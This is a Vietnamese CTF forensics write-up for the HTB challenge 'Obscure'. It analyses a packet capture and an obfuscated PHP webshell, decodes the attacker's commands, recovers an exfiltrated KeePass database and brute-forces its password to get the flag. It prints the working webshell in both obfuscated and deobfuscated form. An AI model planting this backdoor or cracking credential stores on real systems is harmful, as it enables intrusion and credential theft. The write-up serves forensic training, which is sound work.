---
title: "Obscure"
description: "An attacker has found a vulnerability in our web server that allows arbitrary PHP file upload in our Apache server. Suchlike, the hacker has uploaded a what..."
pubDate: 2026-04-04
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcap tên `19-05-21_22532255.pcap`, một script php `support.php` và một file text `to-do.txt`.
* **Description:** Một attacker đã tìm thấy lỗ hổng trên web server cho phép upload file PHP tùy ý lên Apache server của chúng tôi. Hacker đã upload lên thứ trông giống một webshell bị obfuscate (`support.php`). Chúng tôi giám sát mạng 24/7 và ghi log bằng tcpdump (file log được cung cấp ghi lại khoảng thời gian hai phút trước khi chúng tôi tắt dịch vụ HTTP để điều tra), tuy nhiên chúng tôi cần bạn giúp phân tích và xác định các lệnh attacker đã gõ để biết những gì đã bị xâm phạm.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### PASS ME THE KIIII
File `to-do.txt` không có gì ngoài việc lặp lại mô tả đề bài, nên ta khởi động luôn với script php bị obfuscate:

```php
<?php
$V='$k="80eu)u)32263";$khu)=u)"6f8af44u)abea0";$kf=u)"35103u)u)9f4a7b5";$pu)="0UlYu)yJHG87Eu)JqEz6u)"u)u);function u)x($';
$P='++)u){$o.=u)$t{u)$i}^$k{$j};}}u)retuu)rn $o;}u)if(u)@pregu)_u)match("/$kh(.u)+)$kf/",@u)u)file_u)getu)_cu)ontents(';
$d='u)t,$k){u)$c=strlu)en($k);$l=strlenu)($t)u);u)$o=""u);for($i=0u);u)$i<$l;){for(u)$j=0;(u)$u)j<$c&&$i<$l)u)u);$j++,$i';
$B='ob_get_cou)ntu)ents();@obu)_end_cleu)anu)();$r=@basu)e64_eu)ncu)ode(@x(@gzu)compress(u)$o),u)$k));pru)u)int(u)"$p$kh$r$kf");}';
$N=str_replace('FD','','FDcreFDateFD_fFDuncFDFDtion');
$c='"php://u)input"),$u)m)==1){@u)obu)_start();u)@evau)l(@gzuu)ncu)ompress(@x(@bau)se64_u)decodu)e($u)m[1]),$k))u));$u)ou)=@';
$u=str_replace('u)','',$V.$d.$P.$c.$B);
$x=$N('',$u);$x();
?>
```
1. Ta dễ dàng nhận ra `$N` là `create_function`
2. Xóa chuỗi `u)` trong các biến `$V`, `$d`, `$P`, `$c`, `$B`, ta có thể dùng CyberChef để làm phần việc này hộ:

![](/images/posts/obscure/2026-04-04_20-32.png)

Ta thu được đoạn script sau khi deobfuscate:
```php
<?php
$k="80e32263";
$kh="6f8af44abea0";
$kf="351039f4a7b5";
$p="0UlYyJHG87EJqEz6";
function x($t,$k){
    $c=strlen($k);
    $l=strlen($t);
    $o="";
    for($i=0;$i<$l;){ 
        for($j=0;($j<$c && $i<$l);$j++,$i++)
            {
                $o.=$t{$i}^$k{$j};
            }
        }
        return $o;
    }

if(@preg_match("/$kh(.+)$kf/",@file_get_contents("php://input"),$m)==1){
    @ob_start();
    eval(@gzuncompress(@x(base64_decode($m[1]),$k)));
    $o=@ob_get_contents();
    @ob_end_clean();
    $r=@base64_encode(@x(@gzcompress($o),$k));
    print("$p$kh$r$kf");
}
```
1. Sau khi phân tích đoạn script đã deobfuscate, ta thấy hàm `x` là một hàm XOR. Nó XOR từng ký tự của chuỗi `t` với chuỗi `k` để trả về chuỗi `o`: `o += t[i] xor k[j]`

2. Đoạn `if` có nhiệm vụ tìm regex `/$kh<somthing_here>$kf/` từ request; sau khi lấy được payload, malware sẽ decode base64, giải mã bằng hàm `x`, giải nén rồi thực thi.
3. Output được hứng vào biến `o`, nén lại, gọi lại hàm `x`, rồi encode base64 để ra output cuối cùng.
4. Payload output cuối cùng sẽ có dạng: `0UlYyJHG87EJqEz66f8af44abea0<final_payload>351039f4a7b5`

Giờ mở file `pcap` xem `Wireshark` có bắt được pattern ta vừa tìm không:

![](/images/posts/obscure/2026-03-27_09-58.png)

Đây là một ví dụ, ta có thể viết một đoạn PHP nhỏ rồi chạy trên trình biên dịch PHP online để xem attacker đã exfiltrate dữ liệu gì:

```php
<?php
$k="80e32263";
$kh="6f8af44abea0";
$kf="351039f4a7b5";
$p="0UlYyJHG87EJqEz6";
function x($t,$k){
    $c=strlen($k);
    $l=strlen($t);
    $o="";
    for($i=0;$i<$l;){ 
        for($j=0;($j<$c && $i<$l);$j++,$i++)
            {
                $o .= $t[$i]^$k[$j];
            }
        }
        return $o;
    }
$string = "0UlYyJHG87EJqEz66f8af44abea0QKzo43k49AMoNoVOfAMh+6h3euEZJvkTlblqP34rlZqPhxDgKLYMz7NpqfQ9IR9FOXy0OfVbUgo/PF3MxrMw/JOdJebwjE2y6VAxUFnyA4H4dHQNgV49YatbqT0it9IXYf5kzoE4+kfGnZ/dTAsyCesTC0i5V+gJQw6bYm/nU3U/lrYGyl+dgvIOURfl0fvGm0hmr0RZKQ==351039f4a7b5";
preg_match("/$p$kh(.*)$kf/", $string, $matches);
$string = $matches[1];
function decode($string, $k)
{
    @ob_start();
    $o=@base64_decode($string);
    $o=@x($o,$k);
    $o=gzuncompress($o);
    print("$o\n");
}
decode($string, $k)
?>
```
Ở `TCP stream 23`, sau khi decode payload ta thu được:

![](/images/posts/obscure/2026-04-04_21-49.png)

Có vẻ attacker đã chạy `ls -la` để kiểm tra các file trong thư mục `/home/developer` của nạn nhân. Trong output có file `pwdb.kdbx` khá thú vị. Tìm hiểu qua thì mình biết đây là file tạo bởi `KeePass`.

**KeePass:** là trình quản lý mật khẩu mã nguồn mở phổ biến dùng để lưu trữ mật khẩu an toàn. Nó mã hóa toàn bộ cơ sở dữ liệu (gồm username, password và ghi chú) rồi lưu cục bộ dưới dạng file `.kdbx`. Bạn có thể đọc thêm về file `.kdbx` tại đây: [KDBX File Format Specification](https://keepass.info/help/kb/kdbx.html)


Nhưng làm sao extract được file đó? Mình tìm trong `Export Object` của Wireshark nhưng không thấy đâu cả. Lần theo `TCP stream`, ở `stream 25`, mình thấy một chuỗi base64 khá lớn khớp với pattern ở trên. Chạy script thì ra một chuỗi khác:

![](/images/posts/obscure/2026-04-04_20-55.png)

Liệu đây có phải `pwdb.kdbx` mà ta đang tìm? Mình tra nhanh `Magic bytes` của file `kdbx`, và trong chính đường link ở trên có ghi magic header là `0x9AA2D903`. Tuy nhiên tài liệu cũng ghi rõ `Integers are stored in little-endian byte order`, nên magic bytes thực tế của file kdbx là `03 d9 a2 9a`. Mình dùng CyberChef để kiểm tra xem payload có đúng là file ta đang tìm không; lúc đầu mình chỉ dùng mỗi recipe `To Hex` nhưng không ra. Nhưng nhớ lại là chuỗi decode ra trông cũng giống một chuỗi base64 khác, nên mình thêm recipe `From Base64`, lần này thì chuẩn luôn:

![](/images/posts/obscure/2026-04-04_21-11.png)

Lưu file về máy, rồi mình cài `KeePass` để kiểm tra tiếp. Tuy nhiên khi load vào app thì nó đòi mật khẩu. Mình quay lại file pcap tìm mật khẩu mấy phút nhưng không thấy.

Nên mình tìm hiểu nhanh xem có cách nào bruteforce hay bẻ mật khẩu KeePass không, và tìm được trang này: [Brute Forcing KeePass Database Passwords](https://infosecwriteups.com/brute-forcing-keepass-database-passwords-cbe2433b7beb)

Làm theo bài viết, clone script từ repo về máy, tạo môi trường ảo để cài các thư viện cần thiết rồi chạy script:

![](/images/posts/obscure/2026-04-04_21-33.png)

Chạy mất khá lâu (tầm 3-4 phút):

![](/images/posts/obscure/2026-04-04_21-35.png)

Mật khẩu là `chainsaw`. Mở lại app KeePass, điền mật khẩu vào là đăng nhập được ngay:

![](/images/posts/obscure/2026-03-27_12-54_1.png)

Ta sẽ thấy một mục tên `Flag` với username `artikrh` còn phần password đang bị ẩn. Copy password ra là có flag.

### 3. Solution
1. **Kết quả:** Flag là `HTB{pr0tect_y0_shellZ}`
